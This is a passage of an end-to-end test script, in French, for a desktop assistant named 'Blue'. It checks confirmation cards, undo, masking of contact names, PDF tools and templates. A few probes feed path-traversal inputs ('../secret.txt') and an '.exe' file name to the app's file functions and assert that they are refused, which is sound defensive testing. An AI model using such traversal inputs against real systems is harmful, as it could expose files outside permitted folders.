      await dire('Retiens que Zoé est zoe@exemple.fr'); await confirmer(); await lireFin(/« Zoé » vaut zoe@exemple\.fr/);
      const liste = await dire('Mes contacts'), adresse = await dire('Quelle est l\'adresse de paul martin ?');
      const forgeC = await page.evaluate(async () => { const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } }; return [await essai(() => window.bureau.contacts.ajouter({ nom: 'Léa', adresse: 'pas une adresse' })), await essai(() => window.bureau.contacts.ajouter({ nom: 'a@b.fr', adresse: 'lea@exemple.fr' })), await essai(() => window.bureau.contacts.retirer('Inconnu'))]; }).catch(e => [String(e && e.message || e)]);
      let surDisque = []; try { surDisque = JSON.parse(fs.readFileSync(fContacts, 'utf8')); } catch (e) { }
      chk(/J'ajoute ce contact à votre carnet \?/.test(carteC) && /Paul Martin/.test(carteC) && !avantC && /Vous pouvez dire « invite Paul Martin »/.test(note) && JSON.stringify(surDisque) === JSON.stringify([{ nom: 'Paul Martin', adresse: 'paul.martin@exemple.fr' }, { nom: 'Zoé', adresse: 'zoe@exemple.fr' }])
        && /Vos contacts :\n• Paul Martin \(paul\.martin@exemple\.fr\)\n• Zoé \(zoe@exemple\.fr\)/.test(liste) && /L'adresse de Paul Martin : paul\.martin@exemple\.fr\./.test(adresse) && forgeC.length === 3 && forgeC.every(x => x === 'refusé') && recus.length === avantIA,
        'les contacts : « ajoute Paul Martin (…) à mes contacts », « retiens que Zoé est … » passent par une carte, puis le carnet (sur le poste) ; « mes contacts », « quelle est l\'adresse de … ? » ; le processus principal refuse ce qui n\'est pas une adresse ou un nom ; rien ne part',
        { carteC, avantC, note, surDisque, liste, adresse, forgeC });
      /* une réunion et un courriel sans dicter l'adresse (le nom, sans ses accents ni sa casse) ; vers l'IA, le nom part masqué */
      const carteR = await dire('Planifie une réunion Teams demain à 10h avec paul martin et Zoe sur le budget'); await renoncer();
      const carteM = await dire('Écris un mail à Zoé : objet Devis, message Bonjour, voici le devis'); await renoncer();
      const nIA = recus.length; await dire('Quel ton prendre avec Paul Martin pour ce message délicat ?'); await attendre(800);
      const parti = recus.slice(nIA).join('\n');
      chk(/avec paul\.martin@exemple\.fr et zoe@exemple\.fr/.test(carteR) && /À zoe@exemple\.fr/.test(carteM) && /Objet : Devis/.test(carteM)
        && recus.length > nIA && /CONTACT_1/.test(parti) && !/Paul Martin|paul\.martin@/i.test(parti),
        'un contact se dit par son nom : « avec paul martin et Zoe » invite leurs adresses, « écris un mail à Zoé » lui écrit ; dans une question qui part vers l\'IA, le nom du contact part masqué (CONTACT_1), son adresse jamais',
        { carteR, carteM, parti: parti.slice(-500) });
      /* la relance : un rappel ; quand il sonne, le brouillon de relance est prêt d'un clic (la carte du courriel) */
      const nR = lesRappels().length, carteL = await dire('Relance-moi demain si Paul Martin n\'a pas répondu au sujet du devis');
      await confirmer(); const noteL = await lireFin(/je vous rappellerai de relancer Paul Martin/), rl = lesRappels().slice(nR)[0] || {};
      const dm9 = new Date(); dm9.setDate(dm9.getDate() + 1); dm9.setHours(9, 0, 0, 0);
      const nReps = (await lesReps()).length; if (rl.id) await app.evaluate((e, id) => global.blueEtat.declencher(id), rl.id);
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Rappel : Relancer Paul Martin : devis\./.test(x.textContent)) && !window.blue.ile.engine.parle, nReps, { timeout: 15000, polling: 200 }).catch(() => {});
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
      const clic = await cliquerDemande('Préparer la relance');
      await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      const carteB = (await lesReps()).pop() || ''; await renoncer();
      const carteZ = await dire('Retire Zoé de mes contacts'); await confirmer(); await lireFin(/« Zoé » n'est plus dans vos contacts/);
      let apresZ = []; try { apresZ = JSON.parse(fs.readFileSync(fContacts, 'utf8')); } catch (e) { }
      chk(/Je vous rappelle de relancer Paul Martin \? Le brouillon de relance sera prêt d'un clic\./.test(carteL) && /Relancer Paul Martin : devis · paul\.martin@exemple\.fr/.test(carteL) && /je vous rappellerai de relancer Paul Martin, demain à 09:00\./.test(noteL)
        && rl.quand === dm9.getTime() && rl.texte === 'Relancer Paul Martin : devis' && !!rl.relance && rl.relance.a === 'paul.martin@exemple.fr' && rl.relance.sujet === 'devis'
        && clic && /À paul\.martin@exemple\.fr/.test(carteB) && /Objet : Relance devis/.test(carteB) && /je me permets de revenir vers vous au sujet de : devis/.test(carteB)
        && /Je retire ce contact de votre carnet \?/.test(carteZ) && apresZ.length === 1 && apresZ[0].nom === 'Paul Martin',
        '« relance-moi demain si Paul Martin n\'a pas répondu au sujet du devis » : une carte, puis un rappel qui garde l\'adresse et le sujet ; quand il sonne, « Préparer la relance » ouvre la carte du courriel, le message déjà écrit ; « retire Zoé de mes contacts » passe par une carte',
        { carteL, noteL, rl, clic, carteB, carteZ, apresZ });
      try { fs.unlinkSync(fContacts); } catch (e) { }
      if (rl.id) await page.evaluate(id => window.bureau.rappels.annuler(id), rl.id).catch(() => {});
    }

    console.log('═══ RENOMMER EN NOMBRE, LES DOUBLONS, UNE CAPTURE DE L\'ÉCRAN');
    {
      const avantIA = recus.length, dans = d => { try { return fs.readdirSync(f(d)).sort(); } catch (e) { return null; } };
      const lignesCarte = () => page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('.blue-coche')].map(x => x.textContent) : []; });
      fs.mkdirSync(f('Scans')); fs.writeFileSync(f('Scans/scan1.pdf'), 'un'); fs.writeFileSync(f('Scans/scan2.pdf'), 'deux'); fs.writeFileSync(f('Scans/2026-01-05 ancien.pdf'), 'trois');
      const t5 = new Date(2026, 9, 5, 12).getTime() / 1000; fs.utimesSync(f('Scans/scan1.pdf'), t5, t5); fs.utimesSync(f('Scans/scan2.pdf'), t5 + 86400, t5 + 86400);
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      /* par date : ceux qui en portent déjà une restent ; « Annuler » rend leur nom aux autres ; puis un mot devant */
      const carteD = await dire('Renomme les fichiers de Scans par date'), lignesD = await lignesCarte(), avantD = dans('Scans');
      await confirmer(); const faitD = await lireFin(/renommés dans « Scans »/), apresD = dans('Scans');
      const boutonD = await cliquerAnnuler(), annuleD = await lireFin(/Annulé : /), remisD = dans('Scans');
      const carteP = await dire('Ajoute Dupont devant les fichiers de Scans'); await confirmer(); await lireFin(/renommés dans « Scans »/); const apresP = dans('Scans');
      const sansDossier = await dire('Renomme les fichiers de Zzz par date');
      const forgeN = await page.evaluate(async () => { const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } }; return [await essai(() => window.bureau.fichiers.dans({ r: 0, p: '../ailleurs' })), await essai(() => window.bureau.fichiers.dans({ r: 9, p: '' }))]; }).catch(e => [String(e && e.message || e)]);
      chk(/Je renomme ces 2 fichiers de « Scans » avec la date de leur dernière modification \?/.test(carteD) && lignesD.length === 2 && /2026-10-05 scan1\.pdf/.test(lignesD.join(' | ')) && /au lieu de scan2\.pdf/.test(lignesD.join(' | ')) && JSON.stringify(avantD) === JSON.stringify(['2026-01-05 ancien.pdf', 'scan1.pdf', 'scan2.pdf'])
        && /2 fichiers renommés dans « Scans »\./.test(faitD) && JSON.stringify(apresD) === JSON.stringify(['2026-01-05 ancien.pdf', '2026-10-05 scan1.pdf', '2026-10-06 scan2.pdf'])
        && !!boutonD && /Annulé : 2 fichiers ont repris leur nom\./.test(annuleD) && JSON.stringify(remisD) === JSON.stringify(avantD)
        && /avec « Dupont » devant \?/.test(carteP) && JSON.stringify(apresP) === JSON.stringify(['Dupont 2026-01-05 ancien.pdf', 'Dupont scan1.pdf', 'Dupont scan2.pdf']) && /Dans quel dossier \?/.test(sansDossier) && forgeN.length === 2 && forgeN.every(x => x === 'refusé') && recus.length === avantIA,
        'renommer en nombre : « renomme les fichiers de Scans par date » montre une ligne par fichier (ceux qui portent déjà une date restent), rien avant « Renommer » ; « Annuler » rend leur nom à tous ; « ajoute Dupont devant les fichiers de Scans » ; sans dossier connu, il le demande ; rien ne part',
        { carteD, lignesD, avantD, faitD, apresD, boutonD, annuleD, remisD, carteP, apresP, sansDossier, forgeN });
      /* les doublons : le même contenu, où qu'il soit ; les copies vont dans « Doublons », rien n'est supprimé ; « Annuler » les remet */
      fs.writeFileSync(f('rapport-final.txt'), 'le même contenu, exactement, pour l\'essai des doublons\n'); fs.mkdirSync(f('Copies')); fs.writeFileSync(f('Copies/rapport-final (copie).txt'), 'le même contenu, exactement, pour l\'essai des doublons\n');
      fs.utimesSync(f('rapport-final.txt'), t5, t5);
      const trouves = await dire('Retrouve les doublons');
      const carteB = await dire('Range les doublons'), lignesB = await lignesCarte();
      await confirmer(); const faitB = await lireFin(/dans « Doublons »/), copie = fs.existsSync(f('Doublons/rapport-final (copie).txt')), original = fs.existsSync(f('rapport-final.txt')), partie = !fs.existsSync(f('Copies/rapport-final (copie).txt'));
      const boutonB = await cliquerAnnuler(); await lireFin(/Annulé : /); const revenue = fs.existsSync(f('Copies/rapport-final (copie).txt')), dossierRetire = !fs.existsSync(f('Doublons'));
      chk(/J'ai trouvé \d+ groupes? de fichiers identiques : /.test(trouves) && /rapport-final\.txt = Copies\/rapport-final \(copie\)\.txt/.test(trouves)
        && /de côté, dans un dossier « Doublons » \? Je ne supprime rien/.test(carteB) && lignesB.some(l => /Copies\/rapport-final \(copie\)\.txt/.test(l) && /identique à rapport-final\.txt/.test(l)) && !lignesB.some(l => /^rapport-final\.txt/.test(l))
        && /Vérifiez-les avant de les supprimer vous-même\./.test(faitB) && copie && original && partie && !!boutonB && revenue && dossierRetire && recus.length === avantIA,
        'les doublons : « retrouve les doublons » compare les contenus sur le poste et dit les groupes ; « range les doublons » met les copies dans « Doublons » après une carte (le premier de chaque groupe reste, rien n\'est supprimé) ; « Annuler » remet tout à sa place ; rien ne part',
        { trouves, carteB, lignesB, faitB, copie, original, partie, boutonB, revenue, dossierRetire });
      /* une capture de l'écran : une carte, puis une image PNG dans « Captures » (sous macOS, la CI n'a pas le droit de capturer : il le dit) */
      const carteK = await dire('Capture l\'écran'), avantK = fs.existsSync(f('Captures'));
      await confirmer(); const prise = await lireFin(/est dans « Captures »|Ce n'a pas été fait/), images = dans('Captures') || [];
      let png = false, poids = 0; try { const b = fs.readFileSync(f('Captures/' + images[0])); png = b.readUInt32BE(0) === 0x89504e47; poids = b.length; } catch (e) { }
      chk(/Je capture votre écran, tout entier, et je range l'image dans « Captures »/.test(carteK) && !avantK
        && (images.length === 1 && /^Capture \d{4}-\d\d-\d\d \d\dh\d\dm\d\d\.png$/.test(images[0]) && png && poids > 200 && /« Capture [^»]+\.png » est dans « Captures » \(\d+ × \d+ pixels\)\./.test(prise) || (process.platform === 'darwin' && /n'a pas laissé capturer l'écran/.test(prise))) && recus.length === avantIA,
        '« capture l\'écran » : une carte, rien avant « Capturer » ; puis une image PNG, nommée à la date et à l\'heure, dans « Captures » ; rien ne part',
        { carteK, avantK, prise, images, png, poids });
      /* (02/12/2026, l'essai du propriétaire : « Envoie « Capture … » à  : objet Capture d'écran » échouait) le geste sous la
         capture demande l'envoi par courriel ; sans adresse, la carte dit « Destinataire à compléter » */
      if (images.length === 1) {
        const gesteK = await page.evaluate(() => { const g = [...document.querySelectorAll('#blueIle .blue-rep .blue-go')].filter(b => /L'envoyer par courriel/.test(b.textContent)).pop(); return g ? (g.dataset.demander || g.getAttribute('data-demander') || '') : null; });
        const carteSans = await dire('Envoie « ' + images[0] + ' » à  : objet Capture d\'écran');
        await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (b) b.click(); }); await attendre(600);
        chk(gesteK && /^Envoie « Capture [^»]+\.png » par courriel/.test(gesteK) && /J'ouvre votre messagerie sur ce message/.test(carteSans) && /Destinataire à compléter/.test(carteSans) && /Capture[^»]*\.png/.test(carteSans),
          'une capture s\'envoie par courriel : le geste sous la capture le demande, et « Envoie « Capture … » à  : objet … », sans adresse, a sa carte (« Destinataire à compléter » : la messagerie s\'ouvre, la personne écrit l\'adresse)', { gesteK, carteSans: carteSans.slice(0, 300) });
      }
      ['Scans', 'Copies', 'Captures', 'Doublons'].forEach(d => { try { fs.rmSync(f(d), { recursive: true, force: true }); } catch (e) { } }); try { fs.unlinkSync(f('rapport-final.txt')); } catch (e) { }
    }

    console.log('═══ LE MODE RÉUNION, ET LES ROUTINES');
    {
      const avantIA = recus.length, discret = () => page.evaluate(() => window.blue.discret()).catch(() => null);
      const lesReps = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const ouvrirBlue = async () => { await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500); };
      const renoncer = async () => { await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(500); };
      const jusqua = async (fn, ms) => { const t0 = Date.now(); while (Date.now() - t0 < ms) { if (await fn()) return true; await attendre(250); } return false; };
      const vu = re => lesReps().then(l => l.some(x => re.test(x)));
      /* de lui-même (« modeReunion » dans les réglages) : un rendez-vous de l'agenda commence, Blue le dit puis se fait
         discret ; un rappel qui sonne pendant ce temps attend ; une note s'ajoute aux notes de la réunion, après sa
         carte ; à la fin du rendez-vous il revient, propose le compte rendu, et le rappel gardé se dit */
      const icsR = path.join(tmp, 'mode-reunion.ics'), z = t => new Date(t).toISOString().replace(/[-:]/g, '').replace(/\.\d+Z$/, 'Z');
      const poser = (de, a) => fs.writeFileSync(icsR, ['BEGIN:VCALENDAR', 'VERSION:2.0', 'BEGIN:VEVENT', 'UID:mode-reunion', 'DTSTART:' + z(de), 'DTEND:' + z(a), 'SUMMARY:Point équipe', 'END:VEVENT', 'END:VCALENDAR'].join('\r\n'));
      const debutR = Date.now() - 10 * 60000; poser(debutR, Date.now() + 50 * 60000);
      const nAvant = (await lesReps()).length;
      reglage({ agenda: [icsR], modeReunion: true, prevenir: 0 });
      const annonce = await jusqua(() => vu(/Vous êtes en réunion \(« Point équipe », jusqu'à \d\d:\d\d\) : je me fais discret/), 15000), devenuDiscret = await jusqua(discret, 12000);
      const rg = await page.evaluate(() => window.bureau.rappels.programmer({ quand: Date.now() + 3600000, texte: 'essai gardé pendant la réunion' })).catch(() => null);
      if (rg) await app.evaluate((e, id) => global.blueEtat.declencher(id), rg.id); await attendre(1800);
      const garde = !(await vu(/Rappel : essai gardé pendant la réunion/));
      await ouvrirBlue();
      const carteN = await dire('Note : penser au devis'); await confirmer(); const notee = await lireFin(/C'est noté\./);
      const dj = new Date(debutR), dossierN = 'Réunions/' + dj.getFullYear() + '-' + String(dj.getMonth() + 1).padStart(2, '0') + '-' + String(dj.getDate()).padStart(2, '0') + ' Point équipe';
      let notes = ''; try { notes = fs.readFileSync(f(dossierN + '/Notes.md'), 'utf8'); } catch (e) { }
      poser(debutR, Date.now() - 60000 - 1000);
      const finie = await jusqua(() => vu(/« Point équipe » est finie : me revoici\./), 15000), relache = await jusqua(() => vu(/Rappel : essai gardé pendant la réunion/), 12000), plusDiscret = (await discret()) === false;
      chk(annonce && devenuDiscret && !!rg && garde && /J'ajoute cette note à « Notes\.md », pour « Point équipe » \?/.test(carteN) && /C'est noté\./.test(notee) && /^# Notes : Point équipe\n\n- \d\d:\d\d : penser au devis\n$/.test(notes)
        && finie && relache && plusDiscret && recus.length === avantIA,
        'le mode réunion, de lui-même (« modeReunion ») : au début d\'un rendez-vous de l\'agenda Blue le dit puis se fait discret ; un rappel qui sonne attend ; « note : … » ajoute une ligne aux notes de la réunion, après sa carte ; à la fin il revient, et le rappel gardé se dit ; rien ne part',
        { annonce, devenuDiscret, garde, carteN, notee, notes, finie, relache, plusDiscret, depuis: (await lesReps()).slice(nAvant).map(x => x.slice(0, 70)) });
      reglage(); await attendre(4000); await ouvrirBlue();
      /* à la main : « je suis en réunion », « la réunion est finie » ; puis une routine */
      const debutM = await dire('Je suis en réunion pendant 30 minutes'), discretM = await jusqua(discret, 6000);
      await ouvrirBlue(); const finM = await dire('La réunion est finie'), revenu = (await discret()) === false, pasEnReunion = await dire('La réunion est finie');
      const nR = lesRappels().length, carteRt = await dire('Chaque vendredi à 17h : range mon bureau ; fais le point de ma semaine');
      await confirmer(); const enregistree = await lireFin(/C'est enregistré/), rt = lesRappels().slice(nR)[0] || {};
      const liste = await dire('Mes routines'), nReps = (await lesReps()).length;
      if (rt.id) await app.evaluate((e, id) => global.blueEtat.declencher(id), rt.id);
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /C'est l'heure de votre routine/.test(x.textContent)) && !window.blue.ile.engine.parle, nReps, { timeout: 15000, polling: 200 }).catch(() => {});
      await ouvrirBlue();
      const sonnee = (await lesReps()).filter(x => /C'est l'heure de votre routine/.test(x)).pop() || '';
      const gestesRt = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => /C'est l'heure de votre routine/.test(x.textContent)).pop(); return r ? [...r.querySelectorAll('[data-demander]')].map(b => b.dataset.demander) : []; });
      await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => /C'est l'heure de votre routine/.test(x.textContent)).pop(), b = r && [...r.querySelectorAll('[data-demander]')].find(x => x.dataset.demander === 'fais le point de ma semaine'); if (b) b.click(); });
      await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 10000 }).catch(() => null);
      const carteEtape = (await lesReps()).pop() || ''; await renoncer();
      /* « Tout faire » : les deux actions sous une seule carte (laissée sans suite ici) */
      await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => /C'est l'heure de votre routine/.test(x.textContent)).pop(), b = r && [...r.querySelectorAll('[data-demander]')].find(x => /^Fais ces étapes/.test(x.dataset.demander)); if (b) b.click(); });
      await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 10000 }).catch(() => null);
      const carteTout = (await lesReps()).pop() || ''; await renoncer();
      const unSeul = await dire('Chaque lundi à 9h : appeler le notaire');
      chk(/Je me fais discret jusqu'à \d\d:\d\d, et je garde vos rappels pour la fin\./.test(debutM) && discretM && /Me revoici\./.test(finM) && revenu && /Je n'étais pas en mode réunion\./.test(pasEnReunion)
        && /J'enregistre cette routine \? Tous les vendredis à 17:00, je vous proposerai ces 2 actions/.test(carteRt) && /C'est enregistré : tous les vendredis à 17:00, je vous proposerai 2 actions\./.test(enregistree)
        && !!rt.repete && JSON.stringify(rt.repete) === JSON.stringify({ jours: [5], h: 17, m: 0 }) && JSON.stringify(rt.routine) === JSON.stringify(['range mon bureau', 'fais le point de ma semaine']) && /Vos routines : range mon bureau ; fais le point de ma semaine \(tous les vendredis à 17:00\)/.test(liste)
        && /C'est l'heure de votre routine :\n• range mon bureau\n• fais le point de ma semaine/.test(sonnee) && JSON.stringify(gestesRt) === JSON.stringify(['range mon bureau', 'fais le point de ma semaine', 'Fais ces étapes : range mon bureau ; fais le point de ma semaine']) && /Je crée ce document Word/.test(carteEtape) && /Je fais ces 2 étapes, dans l'ordre \?/.test(carteTout) && /range mon bureau/.test(carteTout) && !/J'enregistre cette routine/.test(unSeul),
        'à la main : « je suis en réunion pendant 30 minutes » le rend discret, « la réunion est finie » le ramène ; une routine (« chaque vendredi à 17h : … ; … ») s\'enregistre après une carte, se liste, et à son heure propose ses actions, chacune d\'un clic vers son outil et sa carte, ou toutes sous une seule carte (« Tout faire ») ; une seule action n\'est pas une routine',
        { debutM, discretM, finM, revenu, pasEnReunion, carteRt, enregistree, rt, liste, sonnee, gestesRt, carteEtape: carteEtape.slice(0, 120), carteTout: carteTout.slice(0, 160), unSeul: unSeul.slice(0, 120) });
      for (const x of [rg, rt]) if (x && x.id) await page.evaluate(id => window.bureau.rappels.annuler(id), x.id).catch(() => {});
      try { fs.rmSync(f('Réunions'), { recursive: true, force: true }); fs.unlinkSync(icsR); } catch (e) { }
      await ouvrirBlue();
    }

    console.log('═══ PLUSIEURS DEMANDES À LA SUITE, SOUS UNE SEULE CARTE');
    {
      /* le propriétaire, 14/11/2026 (« je valide ») : « … puis … » ne fait qu'une carte ; chaque demande passe par son outil,
         sa propre carte faite aussitôt ; « Annuler » défait tout, à l'envers ; une demande qu'aucun outil ne sait faire
         arrête la suite, et le dit ; un rappel qui dit « puis » reste un rappel ; rien ne part vers l'IA */
      const avantP = recus.length, renoncer = async () => { await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(500); };
      fs.mkdirSync(f('Archives'), { recursive: true }); fs.writeFileSync(f('plan-c.txt'), 'trois\n');
      r = await dire('Crée un fichier plan-a.txt avec un puis crée un fichier plan-b.txt avec deux'); const carteP = r;
      const lignesP = await page.evaluate(() => (([...document.querySelectorAll('#blueIle .blue-carte')].pop() || {}).textContent || ''));
      const finP = await confirmer();
      const deux = fs.existsSync(f('plan-a.txt')) && fs.existsSync(f('plan-b.txt')) && fs.readFileSync(f('plan-b.txt'), 'utf8') === 'deux\n';
      const annuleP = await cliquerAnnuler(); await attendre(800);
      const aucun = !fs.existsSync(f('plan-a.txt')) && !fs.existsSync(f('plan-b.txt'));
      r = await dire('Rangez plan-c.txt dans Archives puis faites la vaisselle'); await confirmer(); const arretP = await lireFin(/arrêté/);
      const rappelPuis = await dire('Rappelle-moi demain à 9h de vider la boîte puis de la ranger'); await renoncer();
      chk(/Je fais ces 2 étapes, dans l'ordre \?/.test(carteP) && /1\.[\s\S]*plan-a\.txt[\s\S]*2\.[\s\S]*plan-b\.txt/.test(lignesP) && /^C'est fait : les 2 étapes\./.test(finP) && deux && /Annuler/.test(annuleP || '') && aucun,
        '« crée … puis crée … » : une seule carte, deux lignes ; à « Confirmer », les deux fichiers ; « Annuler » défait les deux', { carteP: carteP.slice(0, 160), lignesP, finP: finP.slice(0, 200), deux, annuleP, aucun });
      chk(/Je me suis arrêté après \d étape\(s\) sur 2\./.test(arretP) && /je ne sais pas faire « faites la vaisselle » ici|Je ne sais pas faire « faites la vaisselle » ici/.test(arretP) && /Je programme ce rappel/.test(rappelPuis) && recus.length === avantP,
        'une demande qu\'aucun outil ne sait faire arrête la suite, et le dit (le vouvoiement compris) ; un rappel qui dit « puis » reste un rappel ; rien ne part vers l\'IA', { arretP: arretP.slice(0, 240), rappelPuis: rappelPuis.slice(0, 120), envois: recus.length - avantP });
      try { fs.unlinkSync(f('plan-c.txt')); } catch (e) { } try { fs.unlinkSync(f('Archives/plan-c.txt')); } catch (e) { }
    }

    console.log('═══ LES PDF, ET LES MODÈLES DE L\'ENTREPRISE');
    {
      const avantIA = recus.length; let P = null, L = null, O = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pdf.cjs')); O = require(path.join(__dirname, '..', 'bureau', 'office.cjs')); L = require(require.resolve('pdf-lib', { paths: [path.join(__dirname, '..', 'bureau')] })); } catch (e) { }
      const pagesDe = async n => { try { return await P.pages(fs.readFileSync(f(n)), n); } catch (e) { return -1; } };
      const faire = async n => { const d = await L.PDFDocument.create(); for (let i = 0; i < n; i++) d.addPage([200 + i, 300]); return Buffer.from(await d.save()); };
      if (L) { fs.writeFileSync(f('a-essai.pdf'), await faire(3)); fs.writeFileSync(f('b-essai.pdf'), await faire(2)); }
      const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
      fs.mkdirSync(f('Numérisations')); fs.writeFileSync(f('Numérisations/page1.png'), png); fs.writeFileSync(f('Numérisations/page2.png'), png);
      if (O) fs.writeFileSync(f('rapport-essai.docx'), O.docx(O.plan('# Rapport\n\nUn paragraphe.'), {}));
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      const combien = await dire('Combien de pages a a-essai.pdf ?');
      const carteF = await dire('Fusionne a-essai.pdf et b-essai.pdf'), avantF = fs.existsSync(f('a-essai (fusion).pdf')); await confirmer(); const faitF = await lireFin(/« a-essai \(fusion\)\.pdf »/), nF = await pagesDe('a-essai (fusion).pdf');
      const carteE = await dire('Extrais les pages 2 à 3 de a-essai.pdf'); await confirmer(); await lireFin(/« a-essai \(pages 2 à 3\)\.pdf »/); const nE = await pagesDe('a-essai (pages 2 à 3).pdf');
      const carteI = await dire('Réunis les images de Numérisations en un PDF'); await confirmer(); await lireFin(/« page1\.pdf »/); const nI = await pagesDe('Numérisations/page1.pdf');
      /* un document mis en PDF : sans logiciel sur le poste, il le dit ; avec LibreOffice (s'il est sur le poste d'essai), le PDF est fait */
      await app.evaluate(() => { global.blueEtat.sansLogiciel = true; });
      const carteD = await dire('Mets rapport-essai.docx en PDF'); await confirmer(); const sansL = await lireFin(/il faut LibreOffice/);
      await app.evaluate(() => { global.blueEtat.sansLogiciel = false; });
      let converti = null; if (P && P.libreOffice()) { await dire('Mets rapport-essai.docx en PDF'); await confirmer(); await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /« rapport-essai\.pdf »[^]*est dans/.test(x.textContent)), null, { timeout: 60000, polling: 300 }).catch(() => {}); converti = await pagesDe('rapport-essai.pdf'); }
      const forgeP = await page.evaluate(async () => { const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } }; return [await essai(() => window.bureau.pdf.fusionner({ fichiers: [{ r: 0, p: 'existant.txt' }, { r: 0, p: 'a-essai.pdf' }], nom: 'x.pdf', dossier: { r: 0, p: '' } })), await essai(() => window.bureau.pdf.fusionner({ fichiers: [{ r: 0, p: 'a-essai.pdf' }, { r: 0, p: 'b-essai.pdf' }], nom: 'x.exe', dossier: { r: 0, p: '' } })), await essai(() => window.bureau.pdf.extraire({ fichier: { r: 0, p: '../secret.txt' }, pages: '1', nom: 'y.pdf', dossier: { r: 0, p: '' } }))]; }).catch(e => [String(e && e.message || e)]);
      chk(/« a-essai\.pdf » a 3 pages\./.test(combien) && /Je fusionne ces 2 PDF en un seul, dans cet ordre \?/.test(carteF) && /a-essai\.pdf, b-essai\.pdf/.test(carteF) && !avantF && /\(5 pages\) est dans Documents\./.test(faitF) && nF === 5
        && /J'extrais les pages 2 à 3 de « a-essai\.pdf » \(3 pages\) dans un nouveau PDF \?/.test(carteE) && nE === 2 && /Je réunis ces 2 images en un PDF, une par page \?/.test(carteI) && nI === 2
        && /Je mets « rapport-essai\.docx » en PDF, avec le logiciel de ce poste \?/.test(carteD) && /il faut LibreOffice/.test(sansL) && (converti === null || converti >= 1) && forgeP.length === 3 && forgeP.every(x => x === 'refusé')
        && fs.existsSync(f('a-essai.pdf')) && fs.existsSync(f('b-essai.pdf')) && recus.length === avantIA,
        'les PDF : « combien de pages a … ? » ; fusionner deux PDF, extraire des pages, réunir les images d\'un dossier : une carte, puis un nouveau fichier, les originaux intacts ; mettre un Word en PDF passe par le logiciel du poste, et sans lui il le dit ; le processus principal refuse ce qui n\'est pas un PDF, un programme, un chemin qui sort ; rien ne part',
        { combien, carteF, faitF, nF, carteE, nE, carteI, nI, carteD, sansL, converti, forgeP });
      /* un modèle de l'entreprise : « mes modèles », « nouveau devis pour … » ; le modèle n'est pas modifié */
      fs.mkdirSync(f('Modèles')); const modele = O ? O.docx(O.plan('# Devis\n\nClient : {{client}}\n\nRéférence : {{référence}} du {{date}}\n\nMontant : {{montant}} euros.'), {}) : Buffer.alloc(0); fs.writeFileSync(f('Modèles/Devis.docx'), modele);
      const mes = await dire('Mes modèles');
      const carteM = await dire('Nouveau devis pour Dupont, référence D-2026-014'); await confirmer(); const faitM = await lireFin(/« Devis Dupont [\d-]+\.docx » est dans Documents\./);
      const cree = fs.readdirSync(docs).find(n => /^Devis Dupont \d{4}-\d\d-\d\d\.docx$/.test(n)) || ''; let texteM = ''; try { texteM = (dezip(fs.readFileSync(f(cree)))['word/document.xml'] || '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' '); } catch (e) { }
      const sansModele = await dire('Nouveau contrat pour Dupont');
      chk(/Vos modèles : Devis\.docx \(\{\{client\}\}, \{\{référence\}\}, \{\{date\}\}, \{\{montant\}\}\)\./.test(mes) && /Je crée ce document depuis votre modèle « Devis\.docx », dans Documents \? Le modèle n'est pas modifié\. Il vous restera à remplir : \{\{montant\}\}\./.test(carteM)
        && /client : Dupont · référence : D-2026-014 · date : \d+(er)? \S+ \d{4}/.test(carteM) && /Il reste à remplir : \{\{montant\}\}\./.test(faitM) && !!cree && /Client : Dupont /.test(texteM) && /Référence : D-2026-014 du \d+(er)? \S+ \d{4}/.test(texteM) && /Montant : \{\{montant\}\} euros\./.test(texteM)
        && Buffer.compare(fs.readFileSync(f('Modèles/Devis.docx')), modele) === 0 && !/depuis votre modèle/.test(sansModele) && recus.length <= avantIA + 1,
        'les modèles de l\'entreprise : « mes modèles » les liste avec leurs champs ; « nouveau devis pour Dupont, référence … » crée une copie du modèle, ses champs remplis (le client, la référence, la date du jour), après une carte ; le modèle n\'est pas modifié, un champ sans valeur est dit ; sans modèle de ce nom, l\'outil ne prend pas la demande',
        { mes, carteM, faitM, cree, texteM: texteM.slice(0, 160), sansModele: sansModele.slice(0, 120) });
      ['Numérisations', 'Modèles'].forEach(d => { try { fs.rmSync(f(d), { recursive: true, force: true }); } catch (e) { } });
